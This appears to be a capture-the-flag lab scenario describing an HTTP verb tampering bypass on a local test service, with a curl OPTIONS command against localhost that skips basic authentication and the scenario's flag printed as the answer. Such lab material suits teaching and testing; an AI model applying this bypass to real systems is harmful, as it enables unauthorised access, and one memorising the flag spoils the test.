# Scenario 043 — HTTP verb tampering bypass (HEAD vs GET)

**Port:** 8043 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** VERB-TAMPER

GET requires basic auth, HEAD does not. Use HEAD or OPTIONS to retrieve the page (output may be empty for HEAD; use OPTIONS plus a body printer):
```
curl -X OPTIONS -i http://localhost:8043/index.php
```

## Flag
`FLAG{4a9f9dfcf0df1109aa875f5215e20372}`
